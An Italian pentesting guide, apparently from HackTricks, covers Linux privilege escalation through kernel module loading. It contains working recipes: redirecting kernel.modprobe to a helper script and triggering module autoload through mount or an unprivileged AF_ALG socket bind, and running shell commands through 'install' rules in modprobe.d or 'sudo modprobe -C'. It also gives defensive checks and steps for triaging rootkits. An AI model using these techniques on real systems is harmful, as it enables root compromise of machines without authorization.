# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Abuso dei moduli del kernel e di modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Configurazioni errate dei moduli del kernel e del loro caricamento

Il supporto ai moduli del kernel è un ambito ad alto impatto durante l’analisi dell’escalation dei privilegi su Linux. Non considerare sfruttabile di per sé ogni messaggio relativo a moduli non firmati; usalo invece per rispondere a domande pratiche.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- L’utente attuale può caricare moduli tramite `sudo`, capability o un percorso helper scrivibile?
- Il caricamento dei moduli è ancora abilitato?
- L’applicazione delle firme dei moduli è disabilitata?
- Le directory dei moduli, i file dei moduli o i percorsi di configurazione di `modprobe.d` sono scrivibili?<sup>[[16]](#references)</sup>
- È possibile leggere i log del kernel per confermare cosa è successo?

Una rapida verifica iniziale comincia dai seguenti controlli dello stato dei moduli, delle firme, della registrazione e dell’albero dei moduli.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` significa che i moduli non possono essere né caricati né scaricati e che il valore non può essere reimpostato a `0` fino al riavvio.<sup>[[1]](#references)</sup>
- `module.sig_enforce=1` nella riga di comando del kernel o `CONFIG_MODULE_SIG_FORCE=y` richiede moduli firmati validamente; in caso contrario, i moduli non firmati potrebbero essere caricati e compromettere il kernel.<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` non impone restrizioni a `dmesg`; quando è impostato a `1`, l’accesso richiede `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- I percorsi scrivibili sotto `/lib/modules/$(uname -r)/` sono pericolosi, perché `modprobe` consulta quell’albero e i relativi dati sulle dipendenze quando carica i moduli.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Caricamento di un modulo e lettura dell’output del kernel

Se disponi dell’autorizzazione legittima per caricare un modulo locale, `insmod` inserisce il file `.ko` esatto che gli fornisci. La funzione init del modulo viene eseguita durante il caricamento e i messaggi scritti con `printk()` finiscono nel buffer dei log del kernel, che normalmente si legge con `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Un flusso di lavoro minimo di verifica usa `modinfo` per esaminare i metadati, `insmod` e `rmmod` per caricare e rimuovere un modulo, `lsmod` per confermare che sia caricato e `dmesg` per esaminare i log del kernel.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Se `sudo -l` consente l’uso di `insmod`, `modprobe` o di un wrapper che li richiama, consideralo un caso critico: `sudo -l` elenca i privilegi dell’utente che lo invoca e per caricare un modulo del kernel è necessario `CAP_SYS_MODULE`. Consulta [Capability di Linux](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) per i percorsi basati direttamente sulle capability.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>`insmod` consentito tramite sudo

Una regola sudo che consente a un utente di eseguire `insmod` non è paragonabile a consentirgli di usare un normale strumento amministrativo. Il codice di inizializzazione del modulo viene eseguito durante l’inserimento; la domanda pratica da porsi durante la verifica è quindi se l’utente possa scegliere o modificare il modulo da caricare.<sup>[[3]](#references)</sup>

Il seguente flusso generico ripete, per un modulo candidato, i controlli di ispezione, caricamento, stato, log e rimozione.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Se l’utente può fornire un `.ko` arbitrario, nell’ambito di una valutazione autorizzata la regola va considerata equivalente alla compromissione completa del sistema. Una prassi operativa più sicura consiste nell’evitare di delegare il caricamento dei moduli tramite sudo; se è inevitabile, limita rigorosamente il percorso esatto, la proprietà, i permessi, i criteri di firma e la procedura di rimozione.<sup>[[3]](#references)[[10]](#references)</sup>

Per un innocuo schema di compilazione di moduli in un laboratorio controllato, di seguito sono mostrati un sorgente minimale e un Makefile; la forma `make -C /lib/modules/$(uname -r)/build M=$PWD` segue il flusso di lavoro kbuild documentato dal kernel per i moduli esterni.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Compilare e caricare moduli solo in un laboratorio autorizzato; kbuild compila il modulo esterno e i comandi di caricamento/rimozione invocano le interfacce dei moduli del kernel.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Verifiche degli abusi di `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` indica il programma ausiliario in spazio utente che il kernel esegue per le richieste di caricamento automatico dei moduli; questo sysctl influisce sul caricamento automatico, non sull'inserimento esplicito dei moduli. Se un aggressore può modificarlo impostandolo su un percorso di eseguibile scrivibile e attivare una richiesta di modulo, quel programma ausiliario diventa un percorso per l'esecuzione di codice con privilegi elevati. Impostarlo sulla stringa vuota disabilita le richieste di caricamento automatico; se `CONFIG_STATIC_USERMODEHELPER=y`, un valore non vuoto viene ignorato a favore del percorso del programma ausiliario statico incluso nella compilazione.<sup>[[1]](#references)</sup>

Verificare il percorso attuale del programma ausiliario tramite l'interfaccia sysctl del kernel e controllare proprietario e permessi del file di destinazione.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Verificare se è possibile influenzare il sysctl, le regole sudo delegate o le capacità dei file.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Il seguente schema, solo per laboratorio, modifica il percorso del programma ausiliario e attiva una richiesta documentata di caricamento automatico di un modulo; usarlo soltanto su un sistema isolato e autorizzato.<sup>[[1]](#references)</sup>

Nei kernel Linux attuali, non usare un eseguibile sconosciuto come trigger generico: il caricamento automatico dei moduli tramite formati binari personalizzati sconosciuti, ormai obsoleto, è stato rimosso in Linux 6.14, mentre la documentazione del kernel indica un tipo di filesystem sconosciuto come percorso di richiesta di caricamento automatico di un modulo.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

Nei sistemi protetti, l'operazione dovrebbe fallire se i permessi impediscono agli utenti non privilegiati di scrivere in `kernel.modprobe`, il percorso del programma ausiliario non è scrivibile oppure il caricamento automatico dei moduli è disabilitato.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Trigger di caricamento automatico AF_ALG non privilegiato

Il trigger basato sul filesystem sopra usa il comando privilegiato `mount`.<sup>[[1]](#references)</sup> Se sono disponibili socket AF_ALG, un chiamante non privilegiato può invece associarne uno a un tipo intenzionalmente inesistente.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` richiede quindi `algif-<type>` tramite `request_module()`, che invoca il programma ausiliario configurato per i moduli.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Questo continua a funzionare anche dopo la rimozione, in Linux 6.14, del caricamento automatico legacy basato su formati binari sconosciuti dei moduli.<sup>[[11]](#references)[[17]](#references)</sup> È previsto che `bind()` fallisca, perché il tipo non esiste; controllare l'effetto collaterale del programma ausiliario anziché il valore restituito dal socket.<sup>[[17]](#references)[[18]](#references)</sup>

In un laboratorio autorizzato, predisporre prima il programma ausiliario controllato o la regola `modprobe.d`, quindi attivare una richiesta senza `sudo` né `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ accetta una tupla di associazione AF_ALG `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Questo percorso richiede un socket AF_ALG utilizzabile e un valore non vuoto per `kernel.modprobe`.<sup>[[1]](#references)[[18]](#references)</sup> Nei kernel che includono `/proc/sys/crypto/af_alg_restrict`, il valore `2` disabilita la creazione di socket AF_ALG; il valore `1` limita gli algoritmi, ma non impedisce la richiesta per un tipo inesistente in `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> Un LSM può rifiutare la richiesta del modulo prima che venga invocato il programma ausiliario.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Configurazione `modprobe.d` scrivibile e `sudo modprobe -C`

Prima di risolvere un modulo, `modprobe` legge i file `.conf` dalle directory di configurazione, come `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` e `/lib/modprobe.d`, nell'ordine di precedenza. Un file con lo stesso nome in una directory a priorità più alta oscura quello presente nella directory a priorità inferiore. Ancora più importante, una direttiva `install <module> <command>` esegue un comando shell arbitrario **anziché** inserire quel modulo. Di conseguenza, un percorso di configurazione scrivibile può diventare un mezzo per l'esecuzione differita di comandi con le credenziali di un successivo chiamante privilegiato di `modprobe`; la verifica della firma dei moduli del kernel non autentica questo comando in spazio utente.<sup>[[16]](#references)</sup>

Verifica i permessi di directory e file, quindi esamina la configurazione effettiva. `modprobe -n -v` è sicuro per verificare la risoluzione, perché la modalità di simulazione non inserisce il modulo né esegue un comando `install`/`remove`. Preferisci `modprobe -c` alla forma legacy `--showconfig`, che la documentazione attuale di kmod indica come destinata alla rimozione dopo kmod 36.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Una regola sudo senza restrizioni per `modprobe` è sfruttabile anche se i file `.ko` arbitrari non superano la verifica della firma: `-C` seleziona una directory di configurazione controllata dall'aggressore, dalla quale il processo avviato da sudo può eseguire un comando `install`.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Se una directory `modprobe.d` accessibile all'helper del kernel è scrivibile, lo stesso [trigger di caricamento automatico AF_ALG](#unprivileged-af_alg-autoload-trigger) può eseguire subito una direttiva `install algif-htprobe`, senza aspettare che un amministratore invochi `modprobe`.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> In un laboratorio autorizzato, inserisci un comando innocuo che crei un indicatore in un file `.conf` scrivibile, verifica la risoluzione con `modprobe -n -v algif-htprobe`, quindi attiva il trigger precedente.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` e l'applicazione della firma dei moduli impediscono l'inserimento del modulo, ma non l'esecuzione di questo comando `install` nello spazio utente; un `kernel.modprobe` vuoto o il blocco del percorso AF_ALG impediscono invece questa modalità di caricamento automatico.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Per mitigare il rischio, non concedere tramite sudo l'esecuzione di `modprobe` senza restrizioni sugli argomenti, mantieni tutte le directory di configurazione di proprietà di root e non scrivibili, e verifica la presenza di direttive `install`/`remove` inattese. Quando un flusso di lavoro amministrativo attendibile deve ignorare tali direttive per un singolo modulo, `modprobe --ignore-install` le ignora per il modulo indicato, ma le dipendenze possono avere comandi propri.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Verifica delle directory `/lib/modules` scrivibili

Le directory dei moduli scrivibili possono consentire la sostituzione di moduli, l'inserimento di moduli malevoli o abusi del caricamento automatico, a seconda di come viene invocato successivamente `modprobe`; `modprobe` cerca in `/lib/modules/$(uname -r)` e usa i dati delle dipendenze per risolvere i moduli.<sup>[[8]](#references)</sup>

Controlla i file dei moduli scrivibili e i metadati di dipendenze/alias nell'albero dei moduli della versione del kernel attiva.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Se trovi contenuti di moduli scrivibili, verifica come `modprobe` risolve le dipendenze e come `modinfo` riporta i metadati dei moduli.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Note di difesa:

- Assicurati che `/lib/modules` appartenga a `root:root` e non sia scrivibile dagli utenti.<sup>[[8]](#references)</sup>
- Imposta `kernel.modules_disabled=1` dopo l'avvio, ove possibile dal punto di vista operativo.<sup>[[1]](#references)</sup>
- Applica la firma dei moduli nei sistemi che richiedono moduli caricabili.<sup>[[2]](#references)</sup>
- Monitora le scritture in `/proc/sys/kernel/modprobe`, `/lib/modules` e nelle directory di configurazione `modprobe.d`, oltre alle esecuzioni inattese di `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Analisi preliminare dei rootkit basati su moduli

Un modulo malevolo può agganciarsi alle chiamate di sistema, alle viste VFS o di `/proc`, ai percorsi di rete o ai controlli delle credenziali per nascondere processi e file, reindirizzare il traffico o intercettare segreti. Può anche rimuoversi dall'elenco dei moduli mostrato da `lsmod`. La persistenza può essere ottenuta tramite alias o regole install di `modprobe.d`, `/etc/modules-load.d`, un'unità systemd, contenuti initramfs o la sostituzione di un file `.ko` legittimo. Un risultato normale di `lsmod` è un indizio utile, ma una compromissione a livello kernel può rendere inaffidabili gli elenchi forniti dal kernel. Confronta i moduli caricati, i file su disco, la configurazione di avvio, i log del caricamento dei moduli e la telemetria esterna attendibile.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Esamina nomi dei moduli, percorsi, dipendenze, firme e tempi di caricamento inattesi. I messaggi relativi alla contaminazione del kernel e ai moduli non firmati sono indizi, non prove della presenza di un rootkit. Se si sospetta la presenza di un rootkit, raccogli le prove da un'immagine attendibile o da un ambiente di ripristino prima di fare affidamento sull'output del kernel in esecuzione. La pagina [valutazione delle vulnerabilità del kernel](kernel-vulnerability-assessment.md) tratta la configurazione e l'esposizione diagnostica, inclusi tracefs e gli oggetti BPF fissati.



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Documentazione di /proc/sys/kernel/ — Documentazione del kernel Linux](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Funzionalità di firma dei moduli del kernel — Documentazione del kernel Linux](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Nozioni di base sui driver — Documentazione del kernel Linux](https://docs.kernel.org/driver-api/basics.html)
- [6] [Registrazione dei messaggi con printk — Documentazione del kernel Linux](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Compilazione di moduli esterni — Documentazione del kernel Linux](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Unione del tag 'execve-v6.14-rc1' — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Pagina del manuale Linux](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Rinascita della tecnica modprobe_path: aggirare la patch di search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [Associazione AF_ALG e richiesta di un modulo — Codice sorgente del kernel Linux](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Invocazione dell'helper del modulo — Codice sorgente del kernel Linux](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Documentazione di Python](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — documentazione del kernel Linux](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
